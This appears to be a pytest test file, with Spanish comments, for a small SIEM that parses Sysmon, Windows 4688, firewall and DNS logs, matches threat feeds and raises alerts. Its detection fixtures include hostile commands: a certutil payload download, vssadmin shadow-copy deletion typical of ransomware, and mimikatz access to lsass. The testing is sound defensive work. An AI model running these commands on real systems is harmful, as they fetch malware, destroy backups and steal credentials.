"""Fase 4: Sysmon, firewall, DNS, amenazas por dominio/destino, equipo silencioso y transporte."""

import asyncio
import ssl
import subprocess
from datetime import timezone
from pathlib import Path

import pytest

from minisiem.engine import Engine
from minisiem.enrich import Enricher, Feed, ThreatIntel, load_assets, parse_feed
from minisiem.heartbeat import Heartbeat
from minisiem.ingest import IngestQueue, Pipeline, read_frames, serve_syslog
from minisiem.parsers import parse_line
from minisiem.parsers.network import parse_filterlog, parse_netfilter
from minisiem.parsers.windows import normalize_windows
from minisiem.rules import Sources, load_rules

ROOT = Path(__file__).resolve().parent.parent
UTC = timezone.utc


@pytest.fixture(scope="module")
def ruleset():
    return load_rules(Sources(ROOT / "rules", ROOT / "lists", ROOT / "exceptions"))


def one(line, kind="syslog"):
    evs = parse_line(line, kind, UTC)
    assert len(evs) == 1
    return evs[0]


# --- Sysmon y 4688 ------------------------------------------------------------------------

SYSMON = "Microsoft-Windows-Sysmon/Operational"


def sysmon(eid, **data):
    return normalize_windows({"EventID": eid, "Channel": SYSMON, "Computer": "PC1",
                              "TimeCreated": "2026-10-23T10:00:00Z", **data}, UTC)


def test_sysmon_process_creation():
    ev = sysmon(1, Image=r"C:\Windows\System32\cmd.exe", CommandLine="cmd /c whoami",
                ParentImage=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                User="PC1\\ana", ProcessId="4321")
    assert ev["log.service"] == "sysmon" and ev["log.category"] == "process_creation"
    assert ev["process.name"] == "cmd.exe" and ev["process.parent.name"] == "WINWORD.EXE"
    assert ev["user.name"] == "ana" and ev["user.domain"] == "PC1" and ev["process.pid"] == 4321
    assert ev["Image"].endswith("cmd.exe")                     # campo original, para reglas de SigmaHQ


def test_sysmon_network_dns_and_access():
    ev = sysmon(3, Image=r"C:\x\a.exe", Protocol="tcp", Initiated="true", SourceIp="192.168.1.5",
                SourcePort="50000", DestinationIp="185.220.101.4", DestinationPort="443")
    assert (ev["network.direction"], ev["destination.ip"], ev["destination.port"]) == ("outbound", "185.220.101.4", 443)
    ev = sysmon(22, Image=r"C:\x\a.exe", QueryName="c2.malo.example", QueryResults="1.2.3.4;")
    assert ev["event.category"] == "dns" and ev["dns.question.name"] == "c2.malo.example"
    ev = sysmon(10, SourceImage=r"C:\t\mimikatz.exe", TargetImage=r"C:\Windows\system32\lsass.exe",
                GrantedAccess="0x1010")
    assert ev["log.category"] == "process_access" and ev["process.target.name"] == "lsass.exe"


def test_sysmon_from_agent_json_via_syslog_listener():
    ev = one('{"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "PC1",'
             ' "TimeCreated": "2026-10-23T10:00:00Z", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe",'
             ' "CommandLine": "certutil -urlcache -f http://x/a.exe"}')
    assert ev["log.category"] == "process_creation" and ev["process.name"] == "certutil.exe"


def test_4688_aliases_and_rules(ruleset):
    ev = normalize_windows({"EventID": 4688, "Computer": "PC1", "TimeCreated": "2026-10-23T10:00:00Z",
                            "NewProcessName": r"C:\Windows\System32\vssadmin.exe",
                            "CommandLine": "vssadmin delete shadows /all /quiet",
                            "ParentProcessName": r"C:\Windows\explorer.exe"}, UTC)
    assert ev["Image"].endswith("vssadmin.exe") and ev["log.category"] == "process_creation"
    titles = {a["rule"]["title"]: a["rule"]["level"] for a in Engine(ruleset, UTC).process(ev)}
    # con SigmaHQ importado también salta su regla equivalente: aquí solo importa la nuestra
    assert titles["Borrado de copias de seguridad de Windows (ransomware)"] == "critical"


def test_category_mismatch_does_not_fire(ruleset):
    # misma línea de comandos pero sin categoría process_creation: no debe saltar
    ev = {"@timestamp": __import__("datetime").datetime(2026, 1, 1, tzinfo=UTC), "log.product": "windows",
          "Image": r"C:\Windows\System32\vssadmin.exe", "CommandLine": "vssadmin delete shadows"}
    assert Engine(ruleset, UTC).process(ev) == []


# --- firewall ---------------------------------------------------------------------------------

def test_ufw_block():
    ev = one("Oct 23 10:00:00 gw kernel: [123456.789] [UFW BLOCK] IN=eth0 OUT= MAC=aa:bb SRC=203.0.113.5"
             " DST=192.168.1.10 LEN=44 TOS=0x00 PREC=0x00 TTL=50 ID=1 PROTO=TCP SPT=40000 DPT=3389 WINDOW=1024 SYN URGP=0")
    assert (ev["event.action"], ev["network.direction"], ev["network.transport"]) == ("firewall_deny", "inbound", "tcp")
    assert (ev["source.ip"], ev["destination.port"], ev["rule.name"]) == ("203.0.113.5", 3389, "UFW BLOCK")
    assert ev["log.category"] == "firewall"


def test_iptables_accept_and_custom_prefix():
    ev = parse_netfilter("IPT-ACCEPT IN=eth0 OUT= SRC=1.2.3.4 DST=10.0.0.1 PROTO=UDP SPT=53 DPT=5353")
    assert ev["event.action"] == "firewall_allow"
    ev = parse_netfilter("nft drop: IN= OUT=eth1 SRC=10.0.0.1 DST=8.8.8.8 PROTO=ICMP TYPE=8")
    assert ev["event.action"] == "firewall_deny" and ev["network.direction"] == "outbound"
    assert parse_netfilter("mensaje sin campos de red") is None


def test_pfsense_filterlog_v4_v6():
    ev = one("<134>Oct 23 10:00:00 pfsense filterlog[123]: 5,,,1000000103,igb0,match,block,in,4,0x0,,64,12345,0,"
             "none,6,tcp,60,203.0.113.5,192.168.1.10,51234,22,0,S,123,,64240,,mss")
    assert ev["log.product"] == "pfsense" and ev["event.action"] == "firewall_deny"
    assert (ev["source.ip"], ev["destination.ip"], ev["destination.port"]) == ("203.0.113.5", "192.168.1.10", 22)
    v6 = parse_filterlog("7,,,1000000105,igb1,match,pass,out,6,0x00,0x00000,64,udp,17,40,2001:db8::1,2001:db8::53,5353,53,40")
    assert (v6["event.action"], v6["network.direction"], v6["destination.port"]) == ("firewall_allow", "outbound", 53)
    assert parse_filterlog("no,es,un,filterlog") is None


def test_port_scan_correlation(ruleset):
    eng = Engine(ruleset, UTC)
    alerts = []
    for port in range(20, 36):
        alerts += eng.process(one(f"Oct 23 10:00:{port:02d} gw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.9"
                                  f" DST=192.168.1.1 PROTO=TCP SPT=40000 DPT={port}"))
    assert [a["rule"]["title"] for a in alerts] == ["Escaneo de puertos (muchos puertos distintos bloqueados)"]


# --- DNS ---------------------------------------------------------------------------------------

def test_dnsmasq_pihole_and_bind():
    q = one("Oct 23 10:00:00 pihole dnsmasq[555]: query[AAAA] WWW.Example.COM from 192.168.1.20")
    assert (q["dns.question.name"], q["dns.question.type"], q["source.ip"]) == ("www.example.com", "AAAA", "192.168.1.20")
    b = one("Oct 23 10:00:01 pihole pihole-FTL[555]: gravity blocked ads.tracker.example is 0.0.0.0")
    assert b["event.action"] == "dns_blocked" and b["dns.blocked"] is True
    r = one("Oct 23 10:00:02 pihole dnsmasq[555]: reply www.example.com is 93.184.216.34")
    assert r["event.action"] is None                            # respuestas: se guardan, sin campos dns
    n = one("Oct 23 10:00:03 ns1 named[77]: client @0x7f1 192.168.1.5#53412 (malo.example): query: malo.example IN A +E(0)K (192.168.1.1)")
    assert (n["source.ip"], n["dns.question.name"]) == ("192.168.1.5", "malo.example")


# --- amenazas por dominio y destino ---------------------------------------------------------------

def test_feed_formats():
    text = "# lista\n0.0.0.0 tracker.example\n127.0.0.1 malo.example # hosts\nbad.example\n1.2.3.4\n0.0.0.0\nlocalhost\n"
    assert parse_feed(text) == ["tracker.example", "malo.example", "bad.example", "1.2.3.4"]


def test_domain_and_destination_threats(tmp_path, ruleset):
    (tmp_path / "f.txt").write_text("malo.example\n185.220.101.0/24\n")
    e = Enricher(intel=ThreatIntel([Feed("f", tmp_path / "f.txt")]))
    dns = e.apply({"event.category": "dns", "dns.question.name": "a.b.malo.example", "source.ip": "192.168.1.5"})
    assert dns["threat.indicator.type"] == "domain" and dns["threat.indicator.value"] == "a.b.malo.example"
    assert e.apply({"dns.question.name": "nomalo.example"}).get("threat.matched") is None   # sufijo, no subcadena
    out = e.apply({"source.ip": "192.168.1.5", "destination.ip": "185.220.101.4"})
    assert out["threat.indicator.field"] == "destination.ip" and out["destination.ip_type"] == "public"
    eng = Engine(ruleset, UTC)
    dns["@timestamp"] = out["@timestamp"] = __import__("datetime").datetime(2026, 1, 1, tzinfo=UTC)
    assert [a["rule"]["title"] for a in eng.process(dns)] == ["Consulta DNS a un dominio en lista de amenazas"]
    assert [a["rule"]["title"] for a in eng.process(out)] == ["Actividad con IP en lista de amenazas"]


# --- equipo silencioso ------------------------------------------------------------------------------

class Clock:
    def __init__(self):
        self.t = 1_000_000.0

    def __call__(self):
        return self.t


def test_heartbeat(tmp_path):
    (tmp_path / "a.yml").write_text(
        "- name: nas01\n  hosts: [nas01, nas01.casa]\n  criticality: critical\n  silence_after: 10m\n"
        "- name: portatil\n  silence_after: never\n- name: srv\n", encoding="utf-8")
    enr = Enricher(assets=load_assets(tmp_path / "a.yml"))
    clock = Clock()
    hb = Heartbeat(after=3600, clock=clock)
    hb.seen({"host.name": "NAS01.casa"}, enr)          # alias del inventario
    hb.seen({"host.name": "desconocido"}, enr)         # no inventariado: se ignora (monitor=inventory)
    clock.t += 5 * 60
    assert hb.check(enr) == []
    clock.t += 6 * 60
    alerts = hb.check(enr)
    assert [(a["host.name"], a["rule"]["level"]) for a in alerts] == [("nas01", "medium")]
    assert hb.check(enr) == []                          # no repite mientras sigue callado
    clock.t += 3600                                     # srv nunca habló: avisa tras la gracia de 1 h
    assert [a["host.name"] for a in hb.check(enr)] == ["srv"]
    back = hb.seen({"host.name": "nas01"}, enr)
    assert back["rule"]["title"] == "Equipo vuelve a enviar logs" and back["rule"]["level"] == "informational"
    enr.adjust_alert(alerts[0])
    assert alerts[0]["rule"]["level"] == "high"         # equipo crítico: sube un nivel
    st = hb.status(enr)
    assert st["portatil"]["after"] is None and st["srv"]["silent"] is True


def test_heartbeat_all_and_config():
    clock = Clock()
    hb = Heartbeat(after=60, monitor="all", clock=clock)
    hb.seen({"host.name": "pi"})
    clock.t += 61
    assert [a["host.name"] for a in hb.check()] == ["pi"]
    assert Heartbeat.from_config({"after": "never"}) is None
    with pytest.raises(ValueError):
        Heartbeat(monitor="algunos")


def test_heartbeat_alert_goes_through_store(tmp_path):
    from minisiem.outputs import SQLiteStore
    clock = Clock()
    hb = Heartbeat(after=60, monitor="all", clock=clock)
    hb.seen({"host.name": "pi"})
    clock.t += 120
    store = SQLiteStore(tmp_path / "h.db")
    eng = Engine(load_rules(Sources(ROOT / "rules", ROOT / "lists", ROOT / "exceptions")), UTC, [store])
    eng.emit(hb.check())
    row = store.db.execute("SELECT title, host, incident_id FROM alerts").fetchone()
    assert row[0] == "Equipo sin enviar logs" and row[1] == "pi" and row[2] == 1
    store.close()


# --- transporte -------------------------------------------------------------------------------------

def frames(data: bytes):
    async def run():
        r = asyncio.StreamReader(limit=1024)
        r.feed_data(data)
        r.feed_eof()
        return [m async for m in read_frames(r)]
    return asyncio.run(run())


def test_framing_octet_counting_and_lf():
    msg = "<38>Oct 23 10:00:00 h app: línea uno\nlínea dos"
    raw = msg.encode()
    data = f"{len(raw)} ".encode() + raw + b"<38>Oct 23 10:00:01 h app: normal\n\n" + b'%d {"EventID":1}' % len(b'{"EventID":1}')
    assert frames(data) == [msg, "<38>Oct 23 10:00:01 h app: normal", '{"EventID":1}']
    assert frames(b"2026-10-23T10:00:00Z h app: empieza por cifra\n") == ["2026-10-23T10:00:00Z h app: empieza por cifra"]
    assert frames(b"sin salto final") == ["sin salto final"]
    with pytest.raises(ValueError):
        frames(b"99999999 x")


class FakePipe:
    def __init__(self):
        self.lines = []

    def handle_line(self, line, kind, host):
        self.lines.append((line, host))


def test_udp_drops_are_counted_tcp_waits():
    async def run():
        q = IngestQueue(FakePipe(), maxsize=2)
        assert q.offer("a", "syslog", "1.1.1.1") and q.offer("b", "syslog", "1.1.1.1")
        assert not q.offer("c", "syslog", "1.1.1.1")
        put = asyncio.create_task(q.put("d", "syslog", "2.2.2.2"))   # TCP espera, no pierde
        await asyncio.sleep(0.01)
        assert not put.done()
        consumer = asyncio.create_task(q.consume())
        await asyncio.wait_for(put, 1)
        await asyncio.sleep(0.01)
        consumer.cancel()
        return q
    q = asyncio.run(run())
    assert [l for l, _ in q.pipeline.lines] == ["a", "b", "d"]
    snap = q.snapshot()
    assert snap["dropped"] == 1 and snap["received"]["udp"] == 3 and snap["received"]["tcp"] == 1


def _make_cert(tmp_path):
    try:
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout",
                        str(tmp_path / "k.pem"), "-out", str(tmp_path / "c.pem"), "-days", "1",
                        "-subj", "/CN=localhost", "-addext", "subjectAltName=DNS:localhost"],
                       check=True, capture_output=True, env={**__import__("os").environ, "MSYS_NO_PATHCONV": "1"})
    except (OSError, subprocess.CalledProcessError):
        pytest.skip("openssl no disponible")


def test_tls_listener_end_to_end(tmp_path):
    _make_cert(tmp_path)

    async def run():
        pipe = FakePipe()
        q = IngestQueue(pipe)
        tls = {"port": 0, "cert": str(tmp_path / "c.pem"), "key": str(tmp_path / "k.pem")}
        # puerto libre
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        tls["port"] = s.getsockname()[1]
        s.close()
        server = asyncio.create_task(serve_syslog(q, "127.0.0.1", None, None, tls))
        consumer = asyncio.create_task(q.consume())
        await asyncio.sleep(0.3)
        ctx = ssl.create_default_context(cafile=str(tmp_path / "c.pem"))
        _, w = await asyncio.open_connection("127.0.0.1", tls["port"], ssl=ctx, server_hostname="localhost")
        for m in ("<38>Oct 23 10:00:00 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2",
                  "<38>Oct 23 10:00:01 h app: multi\nlínea"):
            b = m.encode()
            w.write(f"{len(b)} ".encode() + b)
        await w.drain()
        w.close()
        await asyncio.sleep(0.3)
        server.cancel()
        consumer.cancel()
        return pipe, q
    pipe, q = asyncio.run(run())
    assert [l for l, _ in pipe.lines][1] == "<38>Oct 23 10:00:01 h app: multi\nlínea"
    assert pipe.lines[0][1] == "127.0.0.1" and q.stats["received"]["tls"] == 2


def test_recovery_only_joins_existing_incident(tmp_path):
    from minisiem.outputs import SQLiteStore
    clock = Clock()
    hb = Heartbeat(after=60, monitor="all", clock=clock)
    store = SQLiteStore(tmp_path / "j.db")
    hb.seen({"host.name": "a"})
    clock.t += 120
    store.emit(hb.check()[0])                       # crea incidente
    back = hb.seen({"host.name": "a"})
    assert store.emit(back)["incident"]["id"] == 1  # la vuelta se une a él
    hb.silent["b"] = clock.t                        # vuelta sin incidente previo
    assert store.emit(hb.seen({"host.name": "b"})) is None
    assert store.db.execute("SELECT count(*) FROM incidents").fetchone()[0] == 1
    store.close()
